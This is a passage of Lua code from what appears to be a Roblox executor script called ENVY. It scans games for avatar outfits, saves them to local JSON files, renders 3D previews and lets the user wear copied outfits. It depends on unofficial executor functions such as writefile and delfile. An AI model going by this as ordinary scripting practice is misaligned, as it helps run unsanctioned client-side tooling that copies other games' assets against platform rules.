                        if isArray and kt == "number" then out[#out + 1] = sv
                        else out[tostring(k)] = sv end
                    end
                end
            end
            return out
        end
        return nil -- Instance, function, thread, userdata: never persisted
    end

    local function safeEncode(tbl)
        local ok, res = pcall(function() return HttpService:JSONEncode(tbl) end)
        if ok and type(res) == "string" then return res end
        return nil, tostring(res)
    end

    -- stable, filesystem-safe file name per outfit signature
    local function sigKey(sig, name)
        local h = 5381
        for i = 1, #sig do
            h = (h * 33 + sig:byte(i)) % 4294967296
        end
        local clean = tostring(name or "outfit"):gsub("[^%w_%-]", "_"):sub(1, 40)
        return clean .. "_" .. string.format("%08x", h)
    end

    -- JSON-safe copy of an outfit (no Instances, no Color3/Enum values)
    local function plainOutfit(o)
        local body
        if o.body then
            body = {}
            for k, v in pairs(o.body) do
                if k ~= "snap" and k ~= "geom" then body[k] = v end
            end
        end
        return sanitize({
            name = o.name,
            path = o.path,
            sig = o.sig or outfitSignature(o.items, o.body),
            items = o.items,
            body = body,
            fromPlace = o.fromPlace or game.PlaceId,
            savedAt = os.time(),
            data = o.data, -- the downloaded mannequin (full rebuild data)
        })
    end

    -- make sure an outfit really carries mannequin data before it is written.
    -- If the live model is still around we re-download it here.
    local function ensureData(o)
        if hasRigData(o.data) then return true end
        local m = rawget(o, "model")
        if typeof(m) == "Instance" and m:IsDescendantOf(game) then
            local ok, data = pcall(serializeModel, m)
            if ok and data then o.data = data return true end
        end
        return o.data ~= nil
    end

    -- write every outfit we know about, one file each
    local function saveOutfitFiles(list)
        ensureFolders()
        local report = { files = 0, withData = 0, noData = 0, failed = 0 }
        local index, written = {}, {}
        for _, o in ipairs(list) do
            local sig = o.sig or outfitSignature(o.items, o.body)
            o.sig = sig
            if not written[sig] then
                written[sig] = true
                pcall(ensureData, o)
                local plain = plainOutfit(o)
                local key = sigKey(sig, o.name)
                local path = OUTFIT_DIR .. "/" .. key .. ".json"
                local json, err = safeEncode(plain)
                if json then
                    local okW = pcall(writefile, path, json)
                    if okW then
                        report.files = report.files + 1
                        if hasRigData(plain.data) then report.withData = report.withData + 1
                        else report.noData = report.noData + 1 end
                        table.insert(index, { sig = sig, file = key .. ".json", name = o.name,
                            fromPlace = plain.fromPlace, hasData = hasRigData(plain.data) })
                    else
                        report.failed = report.failed + 1
                        warn("[ENVY SAVE] writefile failed for " .. tostring(o.name))
                    end
                else
                    report.failed = report.failed + 1
                    warn("[ENVY SAVE] encode failed for " .. tostring(o.name) .. ": " .. tostring(err))
                end
            end
        end

        -- merge with whatever the index already holds (other games / older scans)
        local merged, bySig = {}, {}
        for _, e in ipairs(index) do
            if not bySig[e.sig] then bySig[e.sig] = true; table.insert(merged, e) end
        end
        if isfile and readfile and isfile(INDEX_PATH) then
            pcall(function()
                local old = HttpService:JSONDecode(readfile(INDEX_PATH))
                for _, e in ipairs((old and old.outfits) or {}) do
                    if e.sig and not bySig[e.sig] then
                        bySig[e.sig] = true
                        table.insert(merged, e)
                    end
                end
            end)
        end
        local idxJson = safeEncode({ savedAt = os.time(), outfits = merged })
        if idxJson then pcall(writefile, INDEX_PATH, idxJson) end
        LastSaveReport = report
        return report
    end

    local function saveResults()
        if #Results == 0 and #Outfits == 0 and #SavedOutfits == 0 then return false, "nothing to save" end
        if not writefile then return false, "executor has no writefile" end

        ensureFolders()

        local base = SAVE_FOLDER .. "/place_" .. tostring(game.PlaceId)

        -- everything we hold this session: fresh scan + previously loaded library
        local toSave, seenSig = {}, {}
        for _, src in ipairs({ SavedOutfits, Outfits }) do
            for _, o in ipairs(src) do
                local sig = o.sig or outfitSignature(o.items, o.body)
                o.sig = sig
                if not seenSig[sig] then seenSig[sig] = true; table.insert(toSave, o) end
            end
        end

        -- human readable dump
        local outfitLines = {}
        for _, o in ipairs(toSave) do
            table.insert(outfitLines, "== " .. tostring(o.name) .. "  (" .. tostring(o.path) .. ")")
            if o.body then
                local bits = {}
                for k, v in pairs(o.body) do
                    if type(v) == "number" then table.insert(bits, k .. "=" .. string.format("%.2f", v))
                    elseif type(v) == "string" then table.insert(bits, k .. "=" .. v) end
                end
                if o.body.colors then
                    for k, rgb in pairs(o.body.colors) do
                        table.insert(bits, k .. "=" .. table.concat(rgb, ","))
                    end
                end
                table.sort(bits)
                if #bits > 0 then table.insert(outfitLines, "   BODY: " .. table.concat(bits, "  ")) end
            end
            for _, it in ipairs(o.items or {}) do
                table.insert(outfitLines, ("   %-16s %s   [%s]"):format(it.kind, it.id, it.name))
            end
            table.insert(outfitLines, "")
        end
        local okOutfits = false
        if #outfitLines > 0 then
            okOutfits = pcall(writefile, base .. "_outfits.txt", table.concat(outfitLines, "\n"))
        end

        -- PER-OUTFIT FILES (the real persistence)
        local report = saveOutfitFiles(toSave)

        -- legacy combined library, best effort only (can be huge; never fatal)
        pcall(function()
            local library, bySig = {}, {}
            if isfile and isfile(LIB_PATH) and readfile then
                pcall(function()
                    local old = HttpService:JSONDecode(readfile(LIB_PATH))
                    for _, o in ipairs((old and old.outfits) or {}) do
                        if o.sig and not bySig[o.sig] then bySig[o.sig] = true; table.insert(library, o) end
                    end
                end)
            end
            for _, o in ipairs(toSave) do
                local p = plainOutfit(o)
                if p.sig and not bySig[p.sig] then bySig[p.sig] = true; table.insert(library, p) end
            end
            local lj = safeEncode({ savedAt = os.time(), outfits = library })
            if lj then writefile(LIB_PATH, lj) end
        end)

        if report.files > 0 or okOutfits then
            return true, ("%s (%d outfits, %d with full data, %d failed)")
                :format(OUTFIT_DIR, report.files, report.withData, report.failed)
        end
        return false, "write failed"
    end

    -- ============================================================
    -- LIBRARY LOADING — every saved mannequin comes back automatically on
    -- rejoin (any game), rebuilt from its own file
    -- ============================================================
    local LibraryLoaded = false

    local function registerSaved(o)
        if type(o) ~= "table" then return false end
        local sig = o.sig or outfitSignature(o.items or {}, o.body)
        if OutfitSigs[sig] then
            local existing = EntryBySig[sig]
            if existing and not hasRigData(existing.data) and hasRigData(o.data) then
                existing.data = o.data
                existing.body = existing.body or o.body
                existing.items = (existing.items and #existing.items > 0) and existing.items or (o.items or {})
            end
            return false
        end
        OutfitSigs[sig] = true
        local entry = {
            name = o.name or "Saved outfit",
            path = o.path or "saved library",
            items = o.items or {},
            body = o.body,
            data = o.data,
            sig = sig,
            fromPlace = o.fromPlace,
            saved = true,
        }
        EntryBySig[sig] = entry
        table.insert(SavedOutfits, entry)
        table.insert(Outfits, entry)
        return true
    end

    local function loadLibrary()
        if not (readfile and isfile) then return false, 0 end
        local added, missingData = 0, 0

        local function loadFile(path)
            if not isfile(path) then return end
            local ok, decoded = pcall(function() return HttpService:JSONDecode(readfile(path)) end)
            if not ok or type(decoded) ~= "table" then
                warn("[ENVY LOAD] corrupt outfit file: " .. path)
                return
            end
            if decoded.outfits then
                for _, o in ipairs(decoded.outfits) do
                    if registerSaved(o) then
                        added = added + 1
                        if not hasRigData(o.data) then missingData = missingData + 1 end
                    end
                end
            else
                if registerSaved(decoded) then
                    added = added + 1
                    if not hasRigData(decoded.data) then missingData = missingData + 1 end
                end
            end
        end

        -- 1) index of per-outfit files
        if isfile(INDEX_PATH) then
            local ok, idx = pcall(function() return HttpService:JSONDecode(readfile(INDEX_PATH)) end)
            if ok and type(idx) == "table" then
                for _, e in ipairs(idx.outfits or {}) do
                    if e.file then pcall(loadFile, OUTFIT_DIR .. "/" .. e.file) end
                end
            end
        end
        -- 2) anything in the folder the index missed
        if listfiles and isfolder and isfolder(OUTFIT_DIR) then
            pcall(function()
                for _, path in ipairs(listfiles(OUTFIT_DIR)) do
                    if path:sub(-5) == ".json" and not path:find("index%.json$") then
                        pcall(loadFile, path)
                    end
                end
            end)
        end
        -- 3) legacy combined library
        pcall(loadFile, LIB_PATH)

        table.sort(Outfits, function(a, b) return tostring(a.name) < tostring(b.name) end)
        table.sort(SavedOutfits, function(a, b) return tostring(a.name) < tostring(b.name) end)
        LibraryLoaded = true
        if missingData > 0 then
            warn(("[ENVY LOAD] %d saved outfits have no mannequin data (re-scan the game they came from)"):format(missingData))
        end
        return true, added
    end

    -- ============================================================
    -- OUTFITS PAGE
    -- ============================================================
    local outfitFrame = Instance.new("ScrollingFrame")
    outfitFrame.Size = UDim2.new(1, 0, 1, -34)
    outfitFrame.BackgroundColor3 = CARD_BG
    outfitFrame.BorderSizePixel = 0
    outfitFrame.ScrollBarThickness = 3
    outfitFrame.ScrollBarImageColor3 = BORDER2
    outfitFrame.CanvasSize = UDim2.new()
    outfitFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
    outfitFrame.Parent = pages["OUTFITS"]
    corner(outfitFrame, 8)
    stroke(outfitFrame, BORDER)

    local opad = Instance.new("UIPadding")
    opad.PaddingTop = UDim.new(0, 6)
    opad.PaddingLeft = UDim.new(0, 6)
    opad.PaddingRight = UDim.new(0, 6)
    opad.PaddingBottom = UDim.new(0, 6)
    opad.Parent = outfitFrame

    local olayout = Instance.new("UIGridLayout")
    olayout.CellSize = UDim2.new(0.333, -6, 0, 132)
    olayout.CellPadding = UDim2.new(0, 6, 0, 6)
    olayout.SortOrder = Enum.SortOrder.LayoutOrder
    olayout.Parent = outfitFrame
    -- ============================================================
    -- FAVOURITES PAGE (starred outfits only)
    -- ============================================================
    local favFrame = Instance.new("ScrollingFrame")
    favFrame.Size = UDim2.new(1, 0, 1, 0)
    favFrame.BackgroundColor3 = CARD_BG
    favFrame.BorderSizePixel = 0
    favFrame.ScrollBarThickness = 3
    favFrame.ScrollBarImageColor3 = BORDER2
    favFrame.CanvasSize = UDim2.new()
    favFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
    favFrame.Parent = pages["FAVOURITES"]
    corner(favFrame, 8)
    stroke(favFrame, BORDER)

    local fpad = Instance.new("UIPadding")
    fpad.PaddingTop = UDim.new(0, 6)
    fpad.PaddingLeft = UDim.new(0, 6)
    fpad.PaddingRight = UDim.new(0, 6)
    fpad.PaddingBottom = UDim.new(0, 6)
    fpad.Parent = favFrame

    local flayout = Instance.new("UIGridLayout")
    flayout.CellSize = UDim2.new(0.333, -6, 0, 132)
    flayout.CellPadding = UDim2.new(0, 6, 0, 6)
    flayout.SortOrder = Enum.SortOrder.LayoutOrder
    flayout.Parent = favFrame

    local favEmpty = label(pages["FAVOURITES"], "No favourites yet — tap ☆ on an outfit in the OUTFITS tab.", 12, DIM)
    favEmpty.Position = UDim2.fromOffset(12, 12)
    favEmpty.Size = UDim2.new(1, -24, 0, 20)
    favEmpty.ZIndex = 3
    favEmpty.Visible = false

    local outfitSaveBtn = Instance.new("TextButton")
    outfitSaveBtn.Size = UDim2.new(0.40, -3, 0, 28)
    outfitSaveBtn.Position = UDim2.new(0, 0, 1, -28)
    outfitSaveBtn.BackgroundColor3 = CARD_BG
    outfitSaveBtn.Text = "SAVE OUTFITS TO FILE"
    outfitSaveBtn.TextColor3 = DIM
    outfitSaveBtn.Font = Enum.Font.GothamBold
    outfitSaveBtn.TextSize = 11
    outfitSaveBtn.AutoButtonColor = false
    outfitSaveBtn.Parent = pages["OUTFITS"]
    corner(outfitSaveBtn, 6)
    stroke(outfitSaveBtn, BORDER)

    local restoreBtn = Instance.new("TextButton")
    restoreBtn.Size = UDim2.new(0.34, -3, 0, 28)
    restoreBtn.Position = UDim2.new(0.40, 3, 1, -28)
    restoreBtn.BackgroundColor3 = CARD_BG
    restoreBtn.Text = "RESTORE MY OUTFIT"
    restoreBtn.TextColor3 = DIM
    restoreBtn.Font = Enum.Font.GothamBold
    restoreBtn.TextSize = 11
    restoreBtn.AutoButtonColor = false
    restoreBtn.Parent = pages["OUTFITS"]
    corner(restoreBtn, 6)
    stroke(restoreBtn, BORDER)

    local clearBtn = Instance.new("TextButton")
    clearBtn.Size = UDim2.new(0.26, 0, 0, 28)
    clearBtn.Position = UDim2.new(0.74, 3, 1, -28)
    clearBtn.BackgroundColor3 = CARD_BG
    clearBtn.Text = "CLEAR"
    clearBtn.TextColor3 = Color3.fromRGB(255, 110, 110)
    clearBtn.Font = Enum.Font.GothamBold
    clearBtn.TextSize = 11
    clearBtn.AutoButtonColor = false
    clearBtn.Parent = pages["OUTFITS"]
    corner(clearBtn, 6)
    stroke(clearBtn, BORDER)

    restoreBtn.MouseButton1Click:Connect(function()
        local ok, err = restoreOutfit()
        restoreBtn.Text = ok and "RESTORED" or ("FAILED: " .. tostring(err))
        task.delay(1.5, function() restoreBtn.Text = "RESTORE MY OUTFIT" end)
    end)

    -- ViewportFrames have no physics/animator, so Motor6D and Weld joints never
    -- solve on their own: every part of a rebuilt mannequin stays stacked on the
    -- same spot (that is why only floating clothing was visible). We solve the
    -- joint tree manually here so the whole body assembles like a real avatar.
    local function insideAccessory(inst)
        return inst:FindFirstAncestorOfClass("Accessory") ~= nil
            or (inst.FindFirstAncestorWhichIsA and inst:FindFirstAncestorWhichIsA("Hat") ~= nil)
    end

    local function poseRig(model)
        -- rig joints only: welds that live inside an accessory are handled later,
        -- otherwise a stale mannequin weld drags the hair to the wrong spot.
        local jointsByPart0 = {}
        for _, d in ipairs(model:GetDescendants()) do
            if (d:IsA("Motor6D") or d:IsA("Weld")) and d.Part0 and d.Part1 and d.Part0 ~= d.Part1
                and not insideAccessory(d) then
                jointsByPart0[d.Part0] = jointsByPart0[d.Part0] or {}
                table.insert(jointsByPart0[d.Part0], d)
            end
        end

        local root = model:FindFirstChild("HumanoidRootPart")
            or model:FindFirstChild("LowerTorso")
            or model:FindFirstChild("Torso")
            or model:FindFirstChild("UpperTorso")
            or model.PrimaryPart
        if not root then
            for _, d in ipairs(model:GetDescendants()) do
                if d:IsA("BasePart") and not insideAccessory(d) then root = d break end
            end
        end
        if not root then return end

        root.CFrame = CFrame.new()
        local done = { [root] = true }
        local queue = { root }
        local head = 1
        while head <= #queue do
            local p0 = queue[head]
            head = head + 1
            for _, j in ipairs(jointsByPart0[p0] or {}) do
                local p1 = j.Part1
                if p1 and not done[p1] then
                    done[p1] = true
                    pcall(function()
                        p1.CFrame = p0.CFrame * j.C0 * j.C1:Inverse()
                    end)
                    table.insert(queue, p1)
                end
            end
        end

        -- rig attachment points (never from an accessory handle, or hair would
        -- snap onto another hair's attachment and appear duplicated/offset)
        local attachments = {}
        for _, d in ipairs(model:GetDescendants()) do
            if d:IsA("Attachment") and d.Parent and d.Parent:IsA("BasePart")
                and done[d.Parent] and not insideAccessory(d) then
                attachments[d.Name] = attachments[d.Name] or d
            end
        end

        -- default body part per accessory slot, used only when the outfit carries
        -- no weld/attachment data at all (prevents capes + back items landing on
        -- the head, which is what the old head-only fallback did)
        local function part(...)
            for _, n in ipairs({ ... }) do
                local p = model:FindFirstChild(n)
                if p and p:IsA("BasePart") and done[p] then return p end
            end
        end
        local headPart = part("Head")
        local upperTorso = part("UpperTorso", "Torso")
        local lowerTorso = part("LowerTorso", "Torso")
        local SLOT_PART = {
            Hat = headPart, Hair = headPart, Face = headPart, Eyebrow = headPart,
            Eyelash = headPart, Neck = headPart,
            Back = upperTorso, Front = upperTorso, Shoulder = upperTorso,
            Waist = lowerTorso,
        }
        local function slotOf(acc)
            local t = ""
            pcall(function() t = tostring(acc.AccessoryType):gsub("^Enum%.AccessoryType%.", "") end)
            local n = (t ~= "" and t or acc.Name):lower()
            if n:find("hair") then return "Hair" end
            if n:find("back") or n:find("cape") or n:find("wing") or n:find("skate")
                or n:find("bag") or n:find("guitar") or n:find("sword") then return "Back" end
            if n:find("front") then return "Front" end
            if n:find("waist") or n:find("belt") or n:find("tail") then return "Waist" end
            if n:find("shoulder") then return "Shoulder" end
            if n:find("neck") or n:find("scarf") then return "Neck" end
            if n:find("face") or n:find("eye") or n:find("mask") then return "Face" end
            return "Hat"
        end

        local seen = {}
        for _, acc in ipairs(model:GetDescendants()) do
            if (acc:IsA("Accessory") or acc:IsA("Hat")) and not acc:FindFirstAncestorOfClass("Accessory") then
                local handle = acc:FindFirstChild("Handle") or acc:FindFirstChildWhichIsA("BasePart")
                if handle then
                    local mid, tid = "", ""
                    pcall(function()
                        if handle:IsA("MeshPart") then
                            mid, tid = tostring(handle.MeshId), tostring(handle.TextureID)
                        else
                            local sm = handle:FindFirstChildOfClass("SpecialMesh")
                            if sm then mid, tid = tostring(sm.MeshId), tostring(sm.TextureId) end
                        end
                    end)
                    local key = mid .. "|" .. tid .. "|" .. acc.Name
                    if mid ~= "" and seen[key] then
                        acc:Destroy()
                    else
                        seen[key] = true

                        local placed = false

                        -- 1) authoritative: the weld the game itself created inside
                        --    the accessory, pointing at a real body part
                        for _, w in ipairs(acc:GetDescendants()) do
                            if not placed and (w:IsA("Weld") or w:IsA("Motor6D") or w:IsA("WeldConstraint")) then
                                local a, b
                                pcall(function() a, b = w.Part0, w.Part1 end)
                                if a and b then
                                    local body = (done[a] and a) or (done[b] and b)
                                    local isHandleSide = (a == handle or b == handle)
                                    if body and isHandleSide and body ~= handle and w:IsA("JointInstance") then
                                        pcall(function()
                                            if w.Part0 == body then
                                                handle.CFrame = body.CFrame * w.C0 * w.C1:Inverse()
                                            else
                                                handle.CFrame = body.CFrame * w.C1 * w.C0:Inverse()
                                            end
                                            placed = true
                                        end)
                                    end
                                end
                            end
                        end

                        -- 2) attachment pairing (handle attachment name == rig attachment)
                        if not placed then
                            local accAtt
                            for _, c in ipairs(handle:GetChildren()) do
                                if c:IsA("Attachment") and attachments[c.Name] then accAtt = c break end
                            end
                            if accAtt then
                                pcall(function()
                                    handle.CFrame = attachments[accAtt.Name].WorldCFrame * accAtt.CFrame:Inverse()
                                    placed = true
                                end)
                            end
                        end

                        -- 3) slot fallback: right body part, never blindly the head
                        if not placed then
                            local slot = slotOf(acc)
                            local base = SLOT_PART[slot] or headPart or upperTorso
                            if base then
                                local ap = CFrame.new()
                                pcall(function() ap = acc.AttachmentPoint end)
                                local extra = CFrame.new()
                                if slot == "Back" then
                                    extra = CFrame.new(0, 0, base.Size.Z / 2 + handle.Size.Z / 2)
                                elseif slot == "Front" then
                                    extra = CFrame.new(0, 0, -(base.Size.Z / 2 + handle.Size.Z / 2))
                                elseif slot == "Waist" then
                                    extra = CFrame.new(0, -base.Size.Y / 2, 0)
                                end
                                pcall(function()
                                    handle.CFrame = base.CFrame * extra * ap:Inverse()
                                end)
                            end
                        end

                        -- keep multi-part accessories rigid to their handle
                        for _, p in ipairs(acc:GetDescendants()) do
                            if p:IsA("BasePart") and p ~= handle then
                                for _, w in ipairs(p:GetChildren()) do
                                    if (w:IsA("Weld") or w:IsA("Motor6D")) and w.Part0 and w.Part1 then
                                        local other = (w.Part0 == p) and w.Part1 or w.Part0
                                        if other == handle then
                                            pcall(function()
                                                if w.Part0 == handle then
                                                    p.CFrame = handle.CFrame * w.C0 * w.C1:Inverse()
                                                else
                                                    p.CFrame = handle.CFrame * w.C1 * w.C0:Inverse()
                                                end
                                            end)
                                        end
                                    end
                                end
                            end
                        end
                    end
                end
            end
        end
    end

    -- builds a live 3D preview of the WHOLE outfit (body + clothing + accessories)
    -- inside a ViewportFrame, instead of a single accessory thumbnail.
    local function previewModelFor(o)
        local src = nil
        local ok = pcall(function() src = resolveSourceModel(o) end)
        if not ok or not src then return nil end
        local clone
        local ok2 = pcall(function()
            clone = src:Clone()
        end)
        if not ok2 or not clone then return nil end
        for _, d in ipairs(clone:GetDescendants()) do
            if d:IsA("BasePart") then
                d.Anchored = false
                d.CanCollide = false
                d.Transparency = math.min(d.Transparency, 1)
            elseif d:IsA("Script") or d:IsA("LocalScript") or d:IsA("ModuleScript") then
                d:Destroy()
            elseif d:IsA("Humanoid") then
                pcall(function() d.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None end)
            elseif d:IsA("BillboardGui") or d:IsA("SurfaceGui") or d:IsA("ParticleEmitter")
                or d:IsA("Animator") or d:IsA("Sound") then
                d:Destroy()
            end
        end

        pcall(poseRig, clone)

        for _, d in ipairs(clone:GetDescendants()) do
            if d:IsA("BasePart") then d.Anchored = true end
        end
        return clone
    end

    local function outfitViewport(parent, o)
        local vp = Instance.new("ViewportFrame")
        vp.Size = UDim2.new(1, -12, 0, 86)
        vp.Position = UDim2.fromOffset(6, 6)
        vp.BackgroundColor3 = CARD_BG
        vp.BorderSizePixel = 0
        vp.Ambient = Color3.fromRGB(190, 190, 190)
        vp.LightColor = Color3.fromRGB(255, 255, 255)
        vp.LightDirection = Vector3.new(-0.4, -1, -0.6)
        vp.Parent = parent
        corner(vp, 6)

        local model = previewModelFor(o)
        if not model then
            local ph = label(vp, "no preview", 10, BORDER2)
            ph.Size = UDim2.new(1, 0, 1, 0)
            ph.TextXAlignment = Enum.TextXAlignment.Center
            return vp
        end

        model.Parent = vp

        local cam = Instance.new("Camera")
        cam.FieldOfView = 40
        cam.Parent = vp
        vp.CurrentCamera = cam

        task.defer(function()
            local okc = pcall(function()
                -- frame only the visible body/clothing, ignoring invisible rig parts
                local minV, maxV
                for _, d in ipairs(model:GetDescendants()) do
                    if d:IsA("BasePart") and d.Transparency < 1 and d.Name ~= "HumanoidRootPart" then
                        local c, s = d.Position, d.Size * 0.5
                        local lo, hi = c - s, c + s
                        minV = minV and Vector3.new(math.min(minV.X, lo.X), math.min(minV.Y, lo.Y), math.min(minV.Z, lo.Z)) or lo
                        maxV = maxV and Vector3.new(math.max(maxV.X, hi.X), math.max(maxV.Y, hi.Y), math.max(maxV.Z, hi.Z)) or hi
                    end
                end
                local center, size
                if minV and maxV then
                    center = (minV + maxV) * 0.5
                    size = maxV - minV
                else
                    local cf, s = model:GetBoundingBox()
                    center, size = cf.Position, s
                end
                local maxDim = math.max(size.X, size.Y, size.Z)
                local dist = (maxDim / (2 * math.tan(math.rad(cam.FieldOfView / 2)))) * 1.15
                cam.CFrame = CFrame.new(center - Vector3.new(0, 0, dist), center)
            end)
            if not okc then
                cam.CFrame = CFrame.new(Vector3.new(0, 3, -12), Vector3.new(0, 3, 0))
            end
        end)

        return vp
    end

    local renderResults  -- forward declaration (defined with the RESULTS list below)
    -- ============================================================
    -- OUTFIT CARDS (shared by OUTFITS + FAVOURITES)
    -- ============================================================

    -- every outfit we know about right now (current scan + saved library), deduped
    local function allOutfits()
        local seen, list = {}, {}
        for _, o in ipairs(Outfits) do
            local s = o.sig
            if s and not seen[s] then seen[s] = true end
            table.insert(list, o)
        end
        for _, o in ipairs(SavedOutfits) do
            local s = o.sig
            if s and not seen[s] then
                seen[s] = true
                table.insert(list, o)
            end
        end
        return list
    end

    local function favouriteOutfits()
        local out = {}
        for _, o in ipairs(allOutfits()) do
            if o.sig and FavouriteSigs[o.sig] then table.insert(out, o) end
        end
        return out
    end

    local refreshAll  -- forward declaration, re-renders both grids

    local function makeOutfitCard(parent, o, i)
        local card = Instance.new("TextButton")
        card.BackgroundColor3 = BG
        card.BorderSizePixel = 0
        card.AutoButtonColor = false
        card.Text = ""
        card.LayoutOrder = i
        card.Parent = parent
        corner(card, 8)

        local star = Instance.new("TextButton")
        star.Name = "StarToggle"
        star.Size = UDim2.fromOffset(24, 24)
        star.Position = UDim2.new(1, -30, 0, 6)
        star.BackgroundTransparency = 1
        star.Text = (o.sig and FavouriteSigs[o.sig]) and "★" or "☆"
        star.TextColor3 = Color3.new(1, 1, 1)
        star.TextSize = 18
        star.ZIndex = 10
        star.Parent = card
        star.MouseButton1Click:Connect(function()
            local sig = o.sig
            if not sig then
                sig = outfitSignature(o.items, o.body)
                o.sig = sig
            end
            FavouriteSigs[sig] = (not FavouriteSigs[sig]) or nil
            star.Text = FavouriteSigs[sig] and "★" or "☆"
            saveFavourites()
            if FavouriteSigs[sig] then
                saveResults() -- auto-save when favorited
            end
            if refreshAll then refreshAll() end
        end)

        local cs = stroke(card, BORDER)

        outfitViewport(card, o)

        local nameL = label(card, o.name, 10, WHITE, true)
        nameL.Position = UDim2.fromOffset(6, 94)
        nameL.Size = UDim2.new(1, -12, 0, 14)
        nameL.TextTruncate = Enum.TextTruncate.AtEnd

        local wear = Instance.new("TextButton")
        wear.Size = UDim2.new(1, -12, 0, 18)
        wear.Position = UDim2.new(0, 6, 1, -24)
        wear.BackgroundColor3 = CARD_BG
        wear.Text = "WEAR"
        wear.TextColor3 = WHITE
        wear.Font = Enum.Font.GothamBold
        wear.TextSize = 10
        wear.AutoButtonColor = false
        wear.ZIndex = 5
        wear.Parent = card
        corner(wear, 5)
        stroke(wear, BORDER2)

        local function triggerRescan()
            if o.model and o.model.Parent then
                task.spawn(function() pcall(doubleScan, o.model); pcall(renderResults) end)
            end
        end

        local function doWear()
            if wear.Text ~= "WEAR" then return end
            triggerRescan()
            wear.Text = "..."
            task.spawn(function()
                local callOk, ok, applied, failed, err = pcall(wearOutfit, o)
                if callOk and ok then
                    wear.Text = "ON"
                    pcall(function() cs.Color = Color3.fromRGB(120, 220, 150) end)
                else
                    local reason = callOk and err or ok
                    warn("[ENVY WEAR] " .. tostring(reason or "unknown error"))
                    wear.Text = "ERR"
                end
                task.delay(1.5, function()
                    if wear.Parent then wear.Text = "WEAR" end
                    pcall(function() cs.Color = BORDER end)
                end)
            end)
        end

        wear.MouseButton1Click:Connect(doWear)
        card.MouseButton1Click:Connect(doWear)
        return card
    end

    local function clearGrid(frame)
        for _, c in ipairs(frame:GetChildren()) do
            if c:IsA("Frame") or c:IsA("TextButton") then c:Destroy() end
        end
    end

    local function renderOutfits()
        clearGrid(outfitFrame)
        for i, o in ipairs(Outfits) do
            makeOutfitCard(outfitFrame, o, i)
        end
    end

    -- FAVOURITES tab: ONLY the outfits starred with ★
    renderFavourites = function()
        clearGrid(favFrame)
        local favs = favouriteOutfits()
        favEmpty.Visible = (#favs == 0)
        for i, o in ipairs(favs) do
            makeOutfitCard(favFrame, o, i)
        end
    end

    refreshAll = function()
        pcall(renderOutfits)
        pcall(renderFavourites)
    end

    outfitSaveBtn.MouseButton1Click:Connect(function()
        local ok, where = saveResults()
        outfitSaveBtn.Text = ok and ("SAVED " .. #Outfits .. " OUTFITS") or ("FAILED: " .. tostring(where))
        task.delay(1.5, function() outfitSaveBtn.Text = "SAVE OUTFITS TO FILE" end)
    end)

    -- auto-load the saved mannequin library the first time OUTFITS is opened
    onOutfitsTab = function()
        if LibraryLoaded then return end
        local ok, added = loadLibrary()
        if ok then
            renderOutfits()
            if type(added) == "number" and added > 0 then
                outfitSaveBtn.Text = "LOADED " .. added .. " SAVED"
                task.delay(2, function() outfitSaveBtn.Text = "SAVE OUTFITS TO FILE" end)
            end
        end
    end

    -- CLEAR: wipes every stored outfit and deletes the saved files
    local clearArmed = false
    clearBtn.MouseButton1Click:Connect(function()
        if not clearArmed then
            clearArmed = true
            clearBtn.Text = "SURE?"
            task.delay(3, function()
                if clearArmed then clearArmed = false; clearBtn.Text = "CLEAR" end
            end)
            return
        end
        clearArmed = false

        -- favourited outfits survive a clear; unfavourite them first if you want them gone
        local keptEntries, keptSigs, keptFiles = {}, {}, {}
        for _, o in ipairs(SavedOutfits) do
            local sig = o.sig
            if sig and FavouriteSigs[sig] and not keptSigs[sig] then
                keptSigs[sig] = true
                table.insert(keptEntries, o)
                local okKey, key = pcall(sigKey, sig, o.name)
                if okKey and key then keptFiles[tostring(key) .. ".json"] = true end
            end
        end

        Outfits = {}
        SavedOutfits = {}
        OutfitSigs = {}
        EntryBySig = {}
        LibraryLoaded = false

        for _, o in ipairs(keptEntries) do
            OutfitSigs[o.sig] = true
            EntryBySig[o.sig] = o
            table.insert(SavedOutfits, o)
            table.insert(Outfits, o)
        end

        local base = SAVE_FOLDER .. "/place_" .. tostring(game.PlaceId)
        local targets = { LIB_PATH, INDEX_PATH, base .. ".json", base .. "_ids.txt", base .. "_detailed.txt", base .. "_outfits.txt" }
        if listfiles and isfolder and isfolder(OUTFIT_DIR) then
            pcall(function()
                for _, p in ipairs(listfiles(OUTFIT_DIR)) do
                    if p:sub(-5) == ".json" then
                        local fileName = p:match("([^/\\]+)$") or p
                        if not keptFiles[fileName] then table.insert(targets, p) end
                    end
                end
            end)
        end
        local deleted = 0
        for _, path in ipairs(targets) do
            local exists = true
            if isfile then
                local okC, res = pcall(isfile, path)
                exists = okC and res
            end
            if exists and delfile then
                if pcall(delfile, path) then deleted = deleted + 1 end
            elseif exists and writefile then
                pcall(writefile, path, "")
                deleted = deleted + 1
            end
        end

        -- rewrite the index so the kept favourites still load next session
        if #keptEntries > 0 then pcall(saveOutfitFiles, keptEntries) end

        renderOutfits()
        if renderFavourites then pcall(renderFavourites) end
        clearBtn.Text = "CLEARED (" .. deleted .. ")"
        task.delay(2, function() clearBtn.Text = "CLEAR" end)
    end)

    local function clearList()
        for _, c in ipairs(listFrame:GetChildren()) do
            if c:IsA("Frame") then c:Destroy() end
        end
    end

    renderResults = function()
        clearList()
        if #Results == 0 then
            local empty = Instance.new("Frame")
            empty.Size = UDim2.new(1, 0, 0, 30)
            empty.BackgroundTransparency = 1
            empty.Parent = listFrame
            return
        end

        for i, r in ipairs(Results) do
            local row = Instance.new("Frame")
            row.Size = UDim2.new(1, 0, 0, 42)
            row.BackgroundColor3 = BG
            row.BorderSizePixel = 0
            row.LayoutOrder = i
            row.Parent = listFrame
            corner(row, 6)
            stroke(row, BORDER)

            local idL = label(row, "rbxassetid://" .. r.id, 12, WHITE, true)
            idL.Position = UDim2.fromOffset(8, 3)
            idL.Size = UDim2.new(1, -70, 0, 18)

            local metaL = label(row, r.source .. "  —  " .. r.path, 10, DIM)
            metaL.Position = UDim2.fromOffset(8, 21)
            metaL.Size = UDim2.new(1, -70, 0, 16)
            metaL.TextTruncate = Enum.TextTruncate.AtEnd

            local cp = Instance.new("TextButton")
            cp.Size = UDim2.fromOffset(50, 22)
            cp.Position = UDim2.new(1, -58, 0, 10)
            cp.BackgroundColor3 = CARD_BG
            cp.Text = "COPY"
            cp.TextColor3 = DIM
            cp.Font = Enum.Font.GothamBold
            cp.TextSize = 10
